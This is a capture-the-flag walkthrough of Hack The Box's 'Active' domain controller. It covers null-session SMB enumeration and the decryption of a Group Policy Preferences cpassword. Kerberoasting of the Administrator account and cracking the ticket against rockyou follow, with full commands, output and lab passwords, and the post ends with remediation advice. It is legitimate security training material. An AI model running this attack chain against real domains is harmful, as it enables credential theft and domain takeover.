---
title: "Active 🟢"
date: 2026-12-06
summary: "An easy-difficulty Active Directory lab where a null session reads an encrypted Group Policy Preferences password off a non-standard share, and the domain's Administrator account is Kerberoastable with a password that cracks from rockyou, giving administrative access on the domain controller."
platforms: ["Hack The Box"]
tags: ["Active Directory"]
difficulty: "Easy"
cover:
  image: "images/machine-card.png"
  alt: "Active machine card"
  hidden: true
---

In this walkthrough, we will be compromising Active, an easy-difficulty Active Directory machine from Hack The Box. The engagement starts with VPN access to a single domain controller and no credentials. A null SMB session can read a non-standard `Replication` share, which holds a Group Policy Preferences file carrying an encrypted password for `SVC_TGS`. gpp-decrypt recovers the password, and BloodHound data collected as `SVC_TGS` shows the domain's `Administrator` account is Kerberoastable. Its ticket cracks from rockyou, and the password gives us administrative access on the domain controller.

![Active machine card](images/machine-card.png)

Created by: [eks & mrb3n](https://app.hackthebox.com/machines/Active)

Let's get started.

## Scope

**Target:** `10.129.95.91`

## RustScan

We start with RustScan to find the open ports quickly. It hands them straight to Nmap, which identifies service versions with `-sV` and runs the default script set with `-sC` to pull banners, certificates, and other details.

```
rustscan -a 10.129.95.91 -- -sC -sV
```

```
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
| dns-nsid: 
|_  bind.version: Microsoft DNS 6.1.7601 (1DB15D39)
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-12-07 00:10:17Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 127
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 127
5722/tcp  open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
47001/tcp open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49152/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49153/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49154/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49155/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49157/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
49158/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49162/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49166/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49169/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows
```

Standard domain controller ports across the board. DNS on 53, Kerberos on 88, LDAP on 389, LDAPS on 636, the global catalog on 3268 and 3269, and SMB on 445. The DNS banner identifies the host as Windows Server 2008 R2 SP1, and the LDAP banner gives us the domain as `active.htb`, which we add to `/etc/hosts` before continuing.

## SMB Enumeration

With no credentials the cheapest thing to test is anonymous access, so we check a null session and enumerate shares.

```
nxc smb 10.129.95.91 -u '' -p '' --shares
```

```
SMB         10.129.95.91    445    DC               [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:DC) (domain:active.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.95.91    445    DC               [+] active.htb\: 
SMB         10.129.95.91    445    DC               [*] Enumerated shares
SMB         10.129.95.91    445    DC               Share           Permissions     Remark
SMB         10.129.95.91    445    DC               -----           -----------     ------
SMB         10.129.95.91    445    DC               ADMIN$                          Remote Admin
SMB         10.129.95.91    445    DC               C$                              Default share
SMB         10.129.95.91    445    DC               IPC$                            Remote IPC
SMB         10.129.95.91    445    DC               NETLOGON                        Logon server share 
SMB         10.129.95.91    445    DC               Replication     READ            
SMB         10.129.95.91    445    DC               SYSVOL                          Logon server share 
SMB         10.129.95.91    445    DC               Users                           
```

![Null SMB share enumeration](images/smb-null-shares.png)

*The null SMB session listing shares, with READ on the non-standard Replication share*

The null logon is accepted, and the listing shows two non-standard shares, `Replication` and `Users`, with READ on `Replication` only.

## Access as SVC_TGS

We connect to `Replication` with smbclient.

```
smbclient //10.129.95.91/'Replication'
```

```
Password for [WORKGROUP\kali]:
Anonymous login successful
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Sat Jul 21 06:37:44 2018
  ..                                  D        0  Sat Jul 21 06:37:44 2018
  active.htb                          D        0  Sat Jul 21 06:37:44 2018

                5217023 blocks of size 4096. 207613 blocks available
smb: \> cd active.htb
smb: \active.htb\> cd Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\> dir
  .                                   D        0  Sat Jul 21 06:37:44 2018
  ..                                  D        0  Sat Jul 21 06:37:44 2018
  Groups.xml                          A      533  Wed Jul 18 16:46:06 2018

                5217023 blocks of size 4096. 317461 blocks available
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\> get Groups.xml
getting file \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\Groups.xml of size 533 as Groups.xml (1.4 KiloBytes/sec) (average 1.4 KiloBytes/sec)
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\> 
```

![Smbclient browsing Replication](images/smbclient-replication.png)

*smbclient browsing Replication down to Groups.xml in the Default Domain Policy folder*

The share is laid out like SYSVOL. Under `Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}`, the Default Domain Policy folder, `MACHINE\Preferences\Groups` holds `Groups.xml`. We download it and read it locally.

```
cat Groups.xml
```

```
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}"><User clsid="{DF5F1855-51E5-4d24-8B1A-D9BDE98BA1D1}" name="active.htb\SVC_TGS" image="2" changed="2018-07-18 20:46:06" uid="{EF57DA28-5F69-4530-A59E-AAB58578219D}"><Properties action="U" newName="" fullName="" description="" cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ" changeLogon="0" noChange="1" neverExpires="1" acctDisabled="0" userName="active.htb\SVC_TGS"/></User>
</Groups>
```

![Groups.xml contents](images/groups-xml.png)

*Groups.xml from the Replication share, holding a cpassword for active.htb\SVC_TGS*

The entry for `active.htb\SVC_TGS` carries a `cpassword`, the attribute where Group Policy Preferences stores a password configured in a preference. The value is AES-encrypted with a single static key, and Microsoft publishes that key in its own protocol documentation, so anyone who can read the file can decrypt the password. gpp-decrypt applies that key to a `cpassword` and prints the password.

```
gpp-decrypt edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ
```

```
GPPstillStandingStrong2k18
```

![gpp-decrypt output](images/gpp-decrypt.png)

*gpp-decrypt turning the cpassword into the SVC_TGS password*

Decrypted. We validate it with NetExec.

```
nxc smb 10.129.95.91 -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18' --shares
```

```
SMB         10.129.95.91    445    DC               [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:DC) (domain:active.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.95.91    445    DC               [+] active.htb\SVC_TGS:GPPstillStandingStrong2k18 
SMB         10.129.95.91    445    DC               [*] Enumerated shares
SMB         10.129.95.91    445    DC               Share           Permissions     Remark
SMB         10.129.95.91    445    DC               -----           -----------     ------
SMB         10.129.95.91    445    DC               ADMIN$                          Remote Admin
SMB         10.129.95.91    445    DC               C$                              Default share
SMB         10.129.95.91    445    DC               IPC$                            Remote IPC
SMB         10.129.95.91    445    DC               NETLOGON        READ            Logon server share 
SMB         10.129.95.91    445    DC               Replication     READ            
SMB         10.129.95.91    445    DC               SYSVOL          READ            Logon server share 
SMB         10.129.95.91    445    DC               Users           READ  
```

![SVC_TGS SMB access](images/svc-tgs-shares.png)

*Validating SVC_TGS credentials with NetExec*

Credentials confirmed. `SVC_TGS` picks up READ on `NETLOGON`, `SYSVOL`, and `Users`, so we open `Users`.

```
smbclient //10.129.95.91/'Users' -U 'active.htb\SVC_TGS%GPPstillStandingStrong2k18'
```

```
Try "help" to get a list of possible commands.
smb: \> dir
  .                                  DR        0  Sat Jul 21 10:39:20 2018
  ..                                 DR        0  Sat Jul 21 10:39:20 2018
  Administrator                       D        0  Mon Jul 16 06:14:21 2018
  All Users                       DHSrn        0  Tue Jul 14 01:06:44 2009
  Default                           DHR        0  Tue Jul 14 02:38:21 2009
  Default User                    DHSrn        0  Tue Jul 14 01:06:44 2009
  desktop.ini                       AHS      174  Tue Jul 14 00:57:55 2009
  Public                             DR        0  Tue Jul 14 00:57:55 2009
  SVC_TGS                             D        0  Sat Jul 21 11:16:32 2018

                5217023 blocks of size 4096. 224838 blocks available
smb: \> cd SVC_TGS\Desktop
smb: \SVC_TGS\Desktop\> dir
  .                                   D        0  Sat Jul 21 11:14:42 2018
  ..                                  D        0  Sat Jul 21 11:14:42 2018
  user.txt                           AR       34  Sun Dec  6 22:41:39 2026

                5217023 blocks of size 4096. 218547 blocks available
```

![SVC_TGS desktop listing](images/user-flag.png)

*smbclient in SVC_TGS's Desktop folder on the Users share, with user.txt listed*

The share holds the user profile folders, and `user.txt` is on `SVC_TGS`'s desktop. The rest of the share turns up nothing useful.

## BloodHound Enumeration

With a working credential, we collect BloodHound data. We point NetExec at the DC for DNS with `--dns-server` so the collector can resolve the domain records it asks for.

```
nxc ldap 10.129.95.91 -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18' --bloodhound --collection All --dns-server 10.129.95.91
```

```
LDAP        10.129.95.91    389    DC               [*] Windows 7 / Server 2008 R2 Build 7601 (name:DC) (domain:active.htb) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.95.91    389    DC               [+] active.htb\SVC_TGS:GPPstillStandingStrong2k18 
LDAP        10.129.95.91    389    DC               Resolved collection methods: objectprops, localadmin, acl, container, psremote, group, trusts, session, dcom, rdp
LDAP        10.129.95.91    389    DC               Done in 0M 20S
LDAP        10.129.95.91    389    DC               Compressing output into /home/kali/.nxc/logs/DC_10.129.95.91_2026-12-06_193608_bloodhound.zip
```

We import the data into BloodHound and run the All Kerberoastable users query, which returns `Administrator`.

![BloodHound Kerberoastable users](images/bloodhound-kerberoastable.png)

*BloodHound's All Kerberoastable users query returning Administrator*

## Access as Administrator

Kerberoasting targets accounts with a Service Principal Name set. Any authenticated domain user can request a service ticket for an SPN, and part of that ticket is encrypted with a key derived from the service account's password. We request the ticket and crack that portion offline.

```
impacket-GetUserSPNs active.htb/'SVC_TGS':'GPPstillStandingStrong2k18' -dc-ip 10.129.95.91 -request -outputfile administrator_hash.txt
```

```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName  Name           MemberOf                                                  PasswordLastSet             LastLogon                   Delegation 
--------------------  -------------  --------------------------------------------------------  --------------------------  --------------------------  ----------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,CN=Users,DC=active,DC=htb  2018-07-18 15:06:40.351723  2026-12-06 22:41:40.964176       

[-] CCache file is not found. Skipping ...
```

![Kerberoasting Administrator](images/kerberoast-administrator.png)

*impacket-GetUserSPNs returning the active/CIFS:445 SPN on Administrator and requesting its ticket*

`Administrator` carries the SPN `active/CIFS:445`, and impacket-GetUserSPNs writes its ticket to `administrator_hash.txt`.

```
cat administrator_hash.txt
```

```
$krb5tgs$23$*Administrator$ACTIVE.HTB$active.htb/Administrator*$d6cb477730b459fc51f19c71db2b6b4b$7945dd8c8dc40bf71a851470e633d5c9e59083923a5406a00e9e2e1293e9f8e08e1d9aa65598456f01ff22e8f2c9801588702ae4d8e0561e2ec9f6469d3588c07db6791b2c508f14ca700b9d4446114d134ddfe271e15aa02d14ee7470a070682ad0af310195b1ced3843e98db9448089b992b3794cf83ad8e978edf509dfd7403f2e7b12697d20b00807c1da0a46ada90f6a591df3e6eaf4e2c71749b2e6d4061112fe8bc983f375be42f544ce7eeee1d06d537533b10d345158a69bb9182be3ab876585c83a903df2b76e1ba9721d14d830afb1d1ad75f779c231e532dfbf4661d87d474c3d1b3db1326486b33cdc90588be98d30dffe4f22650e295bf9ff9840a9e37cfcbfb4cd9c9cca52089a5b9fd88e29773a36e0912c4d9faaea171c1d0db6a3ebb048185e441bed98768043fc49bcb57e41595699d1728a36726710b043a92194c96ae0d0c7e3f9d0fca4ce1bc10cdaf08402271ef57f6a60ab1eea481692fe02d04fe990a6957968111c02873f14c7c01b2147f4376c560f1e7d6db7b9e5d1d8e88c3ec97b8150eac05713321262d9a9ae28619bc7496cff74927f254c69cbdc2b84db36d3686ec561c0136592df2acdea0b2ddc15962dfc1ae0ccf96db5a2d22b81ee25236c6b19673c7ea2de3fac5aabfe626f57debf4dac3bbe7ae61dc5ab9e357319ce9180ed5d51aeec727bbcc635a9992eabe3e18168af3029ff9c9e2cb752bf11120f0f3eb2707a25d1e89b012347ce04d27760661a5ae4f768186d0ee46490b3cb68885c288ed640caa732177c6d60986352f99a28baab46fa898646896ca353d3587c260cc66a9ce0b13e9380ba7487152cf6c9a3937a0f7361141d749f9156b13caab5b8a060c805216472545b668c7e79250f0e3c1878eb88b4f8c5346b77b2ade42da840e455d2c8b93904789d56feb42ccabf960c1ad2d0f978c2ad9f5db8ac640f162398fcdb2b2409f33da2f581152457dd63e4709e7411e06a4f59a652e255e1c837c17c0a20a1cd50190ee8bf62a31a46ae429965b16bd4728fd6cac2bec5b8c2633df3f8995c7225096a1341d63ca0efa402ca0c463612d242849ba24152184fec982d5de7bb355604921fc3ed250dbb5e46e4870aed7ce185bb2ae2cd2a8cfc95005085c54fa26abbb22c7a3cb284421a49041987273a2c120d3cea5e3fa4bd054ac398899db820e98a4ec853a7ca808373dde84abe1ddcda39f9d2b7b1529827bcf89c1fe156019106d8100
```

We crack it with john.

```
john administrator_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS-REP etype 23 [MD4 HMAC-MD5 RC4])
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
Ticketmaster1968 (?)     
1g 0:00:00:02 DONE (2026-12-06 23:09) 0.4132g/s 4354Kp/s 4354Kc/s 4354KC/s Tiffany95..ThirD#112991!
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

![john cracking the Administrator ticket](images/john-administrator.png)

*john recovering Ticketmaster1968 from the Administrator TGS hash*

Cracked. We validate as `Administrator`.

```
nxc smb 10.129.95.91 -u 'administrator' -p 'Ticketmaster1968' --shares
```

```
SMB         10.129.95.91    445    DC               [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:DC) (domain:active.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.95.91    445    DC               [+] active.htb\administrator:Ticketmaster1968 (Pwn3d!)
SMB         10.129.95.91    445    DC               [*] Enumerated shares
SMB         10.129.95.91    445    DC               Share           Permissions     Remark
SMB         10.129.95.91    445    DC               -----           -----------     ------
SMB         10.129.95.91    445    DC               ADMIN$          READ,WRITE      Remote Admin
SMB         10.129.95.91    445    DC               C$              READ,WRITE      Default share
SMB         10.129.95.91    445    DC               IPC$                            Remote IPC
SMB         10.129.95.91    445    DC               NETLOGON        READ,WRITE      Logon server share 
SMB         10.129.95.91    445    DC               Replication     READ            
SMB         10.129.95.91    445    DC               SYSVOL          READ,WRITE      Logon server share 
SMB         10.129.95.91    445    DC               Users           READ  
```

![Administrator SMB access](images/administrator-shares.png)

*Validating Administrator credentials with NetExec*

NetExec's `(Pwn3d!)` marks administrative access on the host. That host is the domain controller, so we now control the domain. We open `Users` again as `Administrator`.

```
smbclient //10.129.95.91/'Users' -U 'active.htb\Administrator%Ticketmaster1968'
```

```
Try "help" to get a list of possible commands.
smb: \> dir
  .                                  DR        0  Sat Jul 21 10:39:20 2018
  ..                                 DR        0  Sat Jul 21 10:39:20 2018
  Administrator                       D        0  Mon Jul 16 06:14:21 2018
  All Users                       DHSrn        0  Tue Jul 14 01:06:44 2009
  Default                           DHR        0  Tue Jul 14 02:38:21 2009
  Default User                    DHSrn        0  Tue Jul 14 01:06:44 2009
  desktop.ini                       AHS      174  Tue Jul 14 00:57:55 2009
  Public                             DR        0  Tue Jul 14 00:57:55 2009
  SVC_TGS                             D        0  Sat Jul 21 11:16:32 2018

                5217023 blocks of size 4096. 284323 blocks available
smb: \> cd Administrator\Desktop
smb: \Administrator\Desktop\> dir
  .                                  DR        0  Thu Jan 21 11:49:47 2021
  ..                                 DR        0  Thu Jan 21 11:49:47 2021
  desktop.ini                       AHS      282  Mon Jul 30 09:50:10 2018
  root.txt                           AR       34  Sun Dec  6 22:41:39 2026

                5217023 blocks of size 4096. 284323 blocks available
```

![Administrator desktop listing](images/root-flag.png)

*smbclient in Administrator's Desktop folder on the Users share, with root.txt listed*

`root.txt` is on `Administrator`'s desktop.

## Final Thoughts

I recognized the `cpassword` in `Groups.xml` on sight and went straight to gpp-decrypt. The other thing that stood out was BloodHound flagging the domain's own Administrator as Kerberoastable, and its ticket cracked in two seconds.

Guest and anonymous SMB access should be off everywhere, not just on domain controllers. A `cpassword` decrypts with a published key, so it is a plaintext credential to anyone who can read the file. Microsoft's 2014 fix keeps new ones from being set but leaves existing files in place, so every Group Policy Preferences file carrying one has to be found and removed, and the account's password changed. An SPN on the domain Administrator account belongs on a gMSA instead, so a roasted ticket produces nothing crackable.

— 0xB1rd
